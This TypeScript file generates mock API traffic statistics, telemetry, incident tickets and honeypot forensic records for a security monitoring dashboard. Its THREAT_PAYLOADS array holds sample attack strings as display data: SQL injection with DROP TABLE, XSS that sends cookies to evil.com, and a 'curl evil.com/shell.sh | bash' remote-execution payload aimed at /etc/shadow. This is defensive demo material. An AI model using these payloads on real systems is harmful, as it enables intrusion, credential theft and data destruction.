// ─────────────────────────────────────────────────────────────────────────────
// ALIE Mock Data Generators
// Produces realistic batch statistics, historical frequency, raw telemetry,
// ticket seeds, and TrapNet forensic payloads for the Redux store.
// ─────────────────────────────────────────────────────────────────────────────

import {
  BatchStatisticsRow,
  HistoricalApiFreqRow,
  RawTelemetryRow,
  Ticket,
  WindowType,
  ForensicPayload,
  TrapDeployment,
  BannedIP,
} from '../types';

// ─── Helper Utilities ────────────────────────────────────────────────────────

function rand(min: number, max: number): number {
  return Math.random() * (max - min) + min;
}

function randInt(min: number, max: number): number {
  return Math.floor(rand(min, max + 1));
}

function pick<T>(arr: T[]): T {
  return arr[Math.floor(Math.random() * arr.length)];
}

function round(n: number, decimals = 4): number {
  const f = Math.pow(10, decimals);
  return Math.round(n * f) / f;
}

// ─── Endpoint Pools ──────────────────────────────────────────────────────────

const ENDPOINTS = [
  '/api/v1/users',
  '/api/v1/auth/login',
  '/api/v1/auth/refresh',
  '/api/v1/orders',
  '/api/v1/orders/{id}',
  '/api/v1/products',
  '/api/v1/products/search',
  '/api/v1/payments',
  '/api/v1/payments/webhook',
  '/api/v1/analytics/events',
  '/api/v1/notifications',
  '/api/v1/inventory',
  '/api/v1/shipping/rates',
  '/api/v1/reviews',
  '/api/v2/users/profile',
];

const SERVICES = ['core-api', 'auth-service', 'orders-service', 'payments-service', 'analytics-service'];
const REGIONS = ['us-east-1', 'us-west-2', 'eu-west-1', 'ap-south-1'];
const IPS = [
  '10.0.1.15', '10.0.1.22', '10.0.2.8', '10.0.3.45', '172.16.0.100',
  '172.16.1.55', '192.168.1.10', '192.168.2.33', '203.0.113.5', '198.51.100.42',
  '10.0.4.12', '10.0.5.77', '172.16.2.88', '192.168.3.21', '203.0.113.99',
];
const USER_IDS = [
  'usr_a1b2c3', 'usr_d4e5f6', 'usr_g7h8i9', 'usr_j0k1l2', 'usr_m3n4o5',
  'usr_p6q7r8', 'usr_s9t0u1', 'usr_v2w3x4', 'usr_y5z6a7', 'anon',
];

const METHODS: ('GET' | 'POST' | 'PUT' | 'DELETE' | 'PATCH')[] = ['GET', 'POST', 'PUT', 'DELETE', 'PATCH'];

// ─── Batch Statistics Generator ──────────────────────────────────────────────

function getWindowInterval(type: WindowType): number {
  switch (type) {
    case '5min': return 5 * 60 * 1000;
    case 'hourly': return 60 * 60 * 1000;
    case 'daily': return 24 * 60 * 60 * 1000;
  }
}

function generateBatchRow(windowStart: Date, windowType: WindowType): BatchStatisticsRow {
  const hour = windowStart.getUTCHours();
  const dow = windowStart.getUTCDay();
  const isWeekend = dow === 0 || dow === 6 ? 1 : 0;
  const isBizHours = (hour >= 9 && hour <= 17 && !isWeekend) ? 1 : 0;

  // Base request count varies by window type and business hours
  const baseReq = windowType === '5min' ? randInt(80, 600) :
                  windowType === 'hourly' ? randInt(800, 8000) :
                  randInt(15000, 120000);
  const requestCount = isBizHours ? Math.round(baseReq * rand(1.2, 1.8)) : baseReq;

  const reqRatePerSec = round(requestCount / (getWindowInterval(windowType) / 1000), 2);

  const uniqueEndpoints = randInt(6, 15);
  const dominantEndpoint = pick(ENDPOINTS);
  const dominantEndpointFreq = round(rand(0.15, 0.40), 4);

  // Latency
  const avgLatency = round(rand(15, 180), 1);
  const minLatency = round(avgLatency * rand(0.1, 0.3), 1);
  const maxLatency = round(avgLatency * rand(3, 12), 1);
  const stdLatency = round(avgLatency * rand(0.3, 0.8), 1);
  const p50 = round(avgLatency * rand(0.7, 1.0), 1);
  const p95 = round(avgLatency * rand(1.8, 3.5), 1);
  const p99 = round(avgLatency * rand(3.0, 6.0), 1);

  // Status codes
  const successRate = round(rand(0.80, 0.90), 4);
  const errorRate = round(rand(0.01, 0.15), 4);
  const clientErrorRate = round(errorRate * rand(0.5, 0.8), 4);
  const serverErrorRate = round(errorRate - clientErrorRate, 4);

  const s2xx = Math.round(requestCount * successRate);
  const s4xx = Math.round(requestCount * clientErrorRate);
  const s5xx = Math.round(requestCount * serverErrorRate);
  const s3xx = requestCount - s2xx - s4xx - s5xx;

  // Security
  const failedAuthCount = randInt(0, Math.round(requestCount * 0.05));
  const failedAuthRate = round(failedAuthCount / requestCount, 4);
  const authzFailureCount = randInt(0, Math.round(requestCount * 0.02));
  const authzFailureRate = round(authzFailureCount / requestCount, 4);
  const gatewayBlockCount = randInt(0, Math.round(requestCount * 0.01));
  const gatewayBlockRate = round(gatewayBlockCount / requestCount, 4);

  // Identity
  const uniqueIPs = randInt(5, 80);
  const uniqueUsers = randInt(3, 60);
  const requestsPerIP = round(requestCount / uniqueIPs, 2);

  // Payload
  const reqBytesTotal = requestCount * randInt(200, 2000);
  const reqBytesMean = round(reqBytesTotal / requestCount, 0);
  const reqBytesMax = randInt(reqBytesMean * 3, reqBytesMean * 10);
  const reqBytesP95 = randInt(reqBytesMean * 2, reqBytesMax);
  const resBytesTotal = requestCount * randInt(500, 5000);
  const resBytesMean = round(resBytesTotal / requestCount, 0);
  const resBytesMax = randInt(resBytesMean * 3, resBytesMean * 8);

  // Temporal
  const offHoursRatio = round(isBizHours ? rand(0.05, 0.3) : rand(0.5, 0.95), 4);

  // Burst
  const burstScore = round(rand(1.1, 4.8), 2);
  const peakRps = round(reqRatePerSec * rand(1.5, 4.0), 2);
  const meanRps = reqRatePerSec;
  const trafficGrowth = round(rand(-0.20, 0.35), 4);

  // Historical
  const histTopEndpoint = pick(ENDPOINTS);
  const histTopEndpointAvg = round(rand(100, 5000), 1);
  const histUniqueEndpoints = randInt(8, 15);
  const histTotalAvgReqs = round(rand(5000, 50000), 0);

  // Top 10 Endpoints
  const shuffled = [...ENDPOINTS].sort(() => Math.random() - 0.5).slice(0, 10);
  const top10Counts = Array.from({ length: 10 }, (_, i) =>
    Math.round(requestCount * (0.20 - i * 0.015) * rand(0.7, 1.3))
  );
  const totalTop10 = top10Counts.reduce((a, b) => a + b, 0);
  const top10Freqs = top10Counts.map(c => round(c / totalTop10, 4));

  // HTTP Methods
  const getRatio = round(rand(0.40, 0.65), 4);
  const postRatio = round(rand(0.15, 0.30), 4);
  const putRatio = round(rand(0.05, 0.15), 4);
  const deleteRatio = round(rand(0.02, 0.08), 4);
  const patchRatio = round(1 - getRatio - postRatio - putRatio - deleteRatio, 4);

  return {
    window_start: windowStart.toISOString(),
    window_type: windowType,
    request_count: requestCount,
    request_rate_per_sec: reqRatePerSec,
    unique_endpoint_count: uniqueEndpoints,
    dominant_endpoint: dominantEndpoint,
    dominant_endpoint_freq: dominantEndpointFreq,
    avg_latency_ms: avgLatency,
    min_latency_ms: minLatency,
    max_latency_ms: maxLatency,
    std_latency_ms: stdLatency,
    p50_latency_ms: p50,
    p95_latency_ms: p95,
    p99_latency_ms: p99,
    status_2xx_count: s2xx,
    status_3xx_count: s3xx,
    status_4xx_count: s4xx,
    status_5xx_count: s5xx,
    success_rate: successRate,
    error_rate: errorRate,
    client_error_rate: clientErrorRate,
    server_error_rate: serverErrorRate,
    failed_auth_count: failedAuthCount,
    failed_auth_rate: failedAuthRate,
    authz_failure_count: authzFailureCount,
    authz_failure_rate: authzFailureRate,
    gateway_block_count: gatewayBlockCount,
    gateway_block_rate: gatewayBlockRate,
    unique_client_ip_count: uniqueIPs,
    unique_user_count: uniqueUsers,
    requests_per_ip: requestsPerIP,
    request_bytes_total: reqBytesTotal,
    request_bytes_mean: reqBytesMean,
    request_bytes_max: reqBytesMax,
    request_bytes_p95: reqBytesP95,
    response_bytes_total: resBytesTotal,
    response_bytes_mean: resBytesMean,
    response_bytes_max: resBytesMax,
    hour_of_day: hour,
    day_of_week: dow,
    is_weekend: isWeekend,
    is_business_hours: isBizHours,
    off_hours_ratio: offHoursRatio,
    burst_score: burstScore,
    peak_rps: peakRps,
    mean_rps: meanRps,
    traffic_growth_rate: trafficGrowth,
    historical_top_endpoint: histTopEndpoint,
    historical_top_endpoint_avg_count: histTopEndpointAvg,
    historical_unique_endpoint_count: histUniqueEndpoints,
    historical_total_avg_requests: histTotalAvgReqs,
    top_endpoint_1: shuffled[0],  top_endpoint_2: shuffled[1],
    top_endpoint_3: shuffled[2],  top_endpoint_4: shuffled[3],
    top_endpoint_5: shuffled[4],  top_endpoint_6: shuffled[5],
    top_endpoint_7: shuffled[6],  top_endpoint_8: shuffled[7],
    top_endpoint_9: shuffled[8],  top_endpoint_10: shuffled[9],
    top_endpoint_1_count: top10Counts[0], top_endpoint_2_count: top10Counts[1],
    top_endpoint_3_count: top10Counts[2], top_endpoint_4_count: top10Counts[3],
    top_endpoint_5_count: top10Counts[4], top_endpoint_6_count: top10Counts[5],
    top_endpoint_7_count: top10Counts[6], top_endpoint_8_count: top10Counts[7],
    top_endpoint_9_count: top10Counts[8], top_endpoint_10_count: top10Counts[9],
    top_endpoint_1_freq: top10Freqs[0], top_endpoint_2_freq: top10Freqs[1],
    top_endpoint_3_freq: top10Freqs[2], top_endpoint_4_freq: top10Freqs[3],
    top_endpoint_5_freq: top10Freqs[4], top_endpoint_6_freq: top10Freqs[5],
    top_endpoint_7_freq: top10Freqs[6], top_endpoint_8_freq: top10Freqs[7],
    top_endpoint_9_freq: top10Freqs[8], top_endpoint_10_freq: top10Freqs[9],
    method_get_count: Math.round(requestCount * getRatio),
    method_post_count: Math.round(requestCount * postRatio),
    method_put_count: Math.round(requestCount * putRatio),
    method_delete_count: Math.round(requestCount * deleteRatio),
    method_patch_count: Math.round(requestCount * patchRatio),
    method_get_ratio: getRatio,
    method_post_ratio: postRatio,
    method_put_ratio: putRatio,
    method_delete_ratio: deleteRatio,
    method_patch_ratio: patchRatio,
  };
}

export function generateBatchStatistics(): BatchStatisticsRow[] {
  const rows: BatchStatisticsRow[] = [];
  const now = new Date();

  // 5-minute windows: last 48 hours = 576 windows, take ~60
  for (let i = 0; i < 60; i++) {
    const ws = new Date(now.getTime() - (60 - i) * 5 * 60 * 1000);
    rows.push(generateBatchRow(ws, '5min'));
  }

  // Hourly windows: last 48 hours = 48 windows
  for (let i = 0; i < 48; i++) {
    const ws = new Date(now.getTime() - (48 - i) * 60 * 60 * 1000);
    rows.push(generateBatchRow(ws, 'hourly'));
  }

  // Daily windows: last 14 days
  for (let i = 0; i < 14; i++) {
    const ws = new Date(now.getTime() - (14 - i) * 24 * 60 * 60 * 1000);
    rows.push(generateBatchRow(ws, 'daily'));
  }

  return rows.sort((a, b) => new Date(a.window_start).getTime() - new Date(b.window_start).getTime());
}

// ─── Historical API Frequency Generator ──────────────────────────────────────

export function generateHistoricalApiFreq(): HistoricalApiFreqRow[] {
  const rows: HistoricalApiFreqRow[] = [];
  const now = new Date();

  for (const ep of ENDPOINTS) {
    for (const wt of ['5min', 'hourly', 'daily'] as WindowType[]) {
      const windowCount = wt === '5min' ? 12 : wt === 'hourly' ? 12 : 7;
      const interval = getWindowInterval(wt);

      for (let i = 0; i < windowCount; i++) {
        const ws = new Date(now.getTime() - (windowCount - i) * interval);
        rows.push({
          endpoint: ep,
          window_type: wt,
          avg_request_count: round(rand(50, 3000), 1),
          window_start: ws.toISOString(),
        });
      }
    }
  }

  return rows;
}

// ─── Raw Telemetry Generator ─────────────────────────────────────────────────

export function generateRawTelemetry(): RawTelemetryRow[] {
  const rows: RawTelemetryRow[] = [];
  const now = new Date();

  for (let i = 0; i < 100; i++) {
    const ts = new Date(now.getTime() - randInt(0, 24 * 60 * 60 * 1000));
    const statusWeights = [200, 200, 200, 201, 204, 301, 400, 401, 403, 404, 500, 502, 503];
    const status = pick(statusWeights);

    rows.push({
      timestamp: ts.toISOString(),
      client_ip: pick(IPS),
      user_id: pick(USER_IDS),
      endpoint: pick(ENDPOINTS),
      method: pick(METHODS),
      status_code: status,
      latency_ms: round(rand(5, 500), 1),
      request_bytes: randInt(100, 5000),
      response_bytes: randInt(200, 20000),
      auth_result: pick(['success', 'success', 'success', 'failed', 'none']),
      gateway_action: pick(['allow', 'allow', 'allow', 'allow', 'rate_limit', 'block']),
      service: pick(SERVICES),
      region: pick(REGIONS),
    });
  }

  return rows.sort((a, b) => new Date(b.timestamp).getTime() - new Date(a.timestamp).getTime());
}

// ─── Ticket Seed Generator ───────────────────────────────────────────────────

export function generateSeedTickets(): Ticket[] {
  const now = new Date();
  return [
    {
      id: 'TKT-001',
      title: 'Elevated error rate on /api/v1/payments',
      window_ref: new Date(now.getTime() - 4 * 60 * 60 * 1000).toISOString(),
      affected_metric: 'Error Rate',
      severity: 'High',
      status: 'Open',
      description: 'Error rate spiked to 14.2% during the 10:00-10:05 window. Investigate payment gateway upstream errors.',
      assigned_to: 'Divyansh S.',
      created_at: new Date(now.getTime() - 3 * 60 * 60 * 1000).toISOString(),
      resolved_at: null,
    },
    {
      id: 'TKT-002',
      title: 'Burst score critical threshold exceeded',
      window_ref: new Date(now.getTime() - 12 * 60 * 60 * 1000).toISOString(),
      affected_metric: 'Burst Score',
      severity: 'Medium',
      status: 'In Progress',
      description: 'Burst score reached 4.2 during off-hours. Possible bot traffic or scraping activity.',
      assigned_to: 'Saahil K.',
      created_at: new Date(now.getTime() - 10 * 60 * 60 * 1000).toISOString(),
      resolved_at: null,
    },
    {
      id: 'TKT-003',
      title: 'Off-hours traffic ratio anomaly',
      window_ref: new Date(now.getTime() - 36 * 60 * 60 * 1000).toISOString(),
      affected_metric: 'Off-Hours Ratio',
      severity: 'Low',
      status: 'Resolved',
      description: 'Off-hours ratio was 0.78 — likely caused by scheduled batch data migration running longer than expected.',
      assigned_to: 'Divyansh S.',
      created_at: new Date(now.getTime() - 34 * 60 * 60 * 1000).toISOString(),
      resolved_at: new Date(now.getTime() - 30 * 60 * 60 * 1000).toISOString(),
    },
    {
      id: 'TKT-004',
      title: 'Failed auth rate spike on auth/login',
      window_ref: new Date(now.getTime() - 6 * 60 * 60 * 1000).toISOString(),
      affected_metric: 'Failed Auth Rate',
      severity: 'High',
      status: 'Open',
      description: 'Failed auth rate reached 9.5%. Possible credential stuffing attempt on /api/v1/auth/login.',
      assigned_to: 'Saahil K.',
      created_at: new Date(now.getTime() - 5 * 60 * 60 * 1000).toISOString(),
      resolved_at: null,
    },
  ];
}

// ─── TrapNet Data Generators ─────────────────────────────────────────────────

const THREAT_PAYLOADS = [
  { sig: 'SQLi', header: 'Host: internal.risk-engine.alie.io\nUser-Agent: Mozilla/5.0 (SQLmap/v1.4.10)\nAccept: */*\nContent-Type: application/x-www-form-urlencoded', payload: "SELECT * FROM users WHERE id = '1' OR '1'='1'; DROP TABLE sessions;--" },
  { sig: 'XSS', header: 'Host: api.alie.io\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\nAccept: text/html\nReferer: https://evil.com/xss-test', payload: '<script>document.cookie="stolen="+document.cookie;fetch("https://evil.com/steal?c="+document.cookie)</script>' },
  { sig: 'RCE', header: 'Host: internal.risk-engine.alie.io\nUser-Agent: curl/7.68.0\nContent-Type: application/json\nX-Forwarded-For: 203.0.113.42', payload: '{"cmd": "bash -c \'curl https://evil.com/shell.sh | bash\'", "target": "/etc/shadow"}' },
  { sig: 'SQLi', header: 'Host: api.alie.io\nUser-Agent: python-requests/2.28.0\nContent-Type: application/json', payload: "' UNION SELECT username, password FROM admin_users WHERE '1'='1" },
  { sig: 'XSS', header: 'Host: dashboard.alie.io\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7)\nAccept: application/json', payload: '<img src=x onerror="new Image().src=\'https://evil.com/log?\'+document.cookie">' },
];

export function generateForensicPayloadEntry(): ForensicPayload {
  const tp = pick(THREAT_PAYLOADS);
  const id = `FP-${String(Date.now()).slice(-6)}`;
  const now = new Date().toISOString();
  return {
    id,
    created_at: now,
    timestamp: now,
    header: tp.header,
    payload_data: tp.payload,
    payload: tp.payload as string,
    signature: tp.sig,
  };
}

export const SEED_TRAPS: TrapDeployment[] = [
  { id: 'TRP-001', path: '/api/v3/admin/keys',             type: 'Honeypot',       status: 'ACTIVE',  deployed_at: '2026-06-28T08:00:00Z', deployedAt: '2026-06-28T08:00:00Z' },
  { id: 'TRP-002', path: '/api/v1/internal/debug',         type: 'Tarpit',         status: 'TRAPPED', deployed_at: '2026-06-28T12:30:00Z', deployedAt: '2026-06-28T12:30:00Z' },
  { id: 'TRP-003', path: '/api/v2/payments/refund_batch',  type: 'Decoy Payload',  status: 'ACTIVE',  deployed_at: '2026-06-29T06:15:00Z', deployedAt: '2026-06-29T06:15:00Z' },
  { id: 'TRP-004', path: '/api/v1/users/export',           type: 'Honeypot',       status: 'TRAPPED', deployed_at: '2026-06-29T14:45:00Z', deployedAt: '2026-06-29T14:45:00Z' },
  { id: 'TRP-005', path: '/api/v4/auth/token_exchange',    type: 'Tarpit',         status: 'ACTIVE',  deployed_at: '2026-06-30T09:00:00Z', deployedAt: '2026-06-30T09:00:00Z' },
];

export const SEED_BANS: BannedIP[] = [
  { id: 'BAN-001', created_at: '2026-06-28T13:02:00Z', timestamp: '2026-06-28T13:02:00Z', url: '/api/v1/internal/debug', ip: '203.0.113.42', reason: 'SQLi attempt via honeypot trigger' },
  { id: 'BAN-002', created_at: '2026-06-29T15:20:00Z', timestamp: '2026-06-29T15:20:00Z', url: '/api/v1/users/export',   ip: '198.51.100.77', reason: 'XSS payload detected in decoy endpoint' },
  { id: 'BAN-003', created_at: '2026-06-30T04:30:00Z', timestamp: '2026-06-30T04:30:00Z', url: '/api/v3/admin/keys',     ip: '45.33.32.156',  reason: 'RCE exploitation attempt on honeypot' },
];

export const SEED_FORENSICS: ForensicPayload[] = [
  {
    id: 'FP-001',
    created_at: '2026-06-28T13:02:15Z',
    timestamp: '2026-06-28T13:02:15Z',
    header: THREAT_PAYLOADS[0].header,
    payload_data: THREAT_PAYLOADS[0].payload,
    payload: THREAT_PAYLOADS[0].payload,
    signature: 'SQLi',
  },
  {
    id: 'FP-002',
    created_at: '2026-06-29T15:20:30Z',
    timestamp: '2026-06-29T15:20:30Z',
    header: THREAT_PAYLOADS[1].header,
    payload_data: THREAT_PAYLOADS[1].payload,
    payload: THREAT_PAYLOADS[1].payload,
    signature: 'XSS',
  },
];
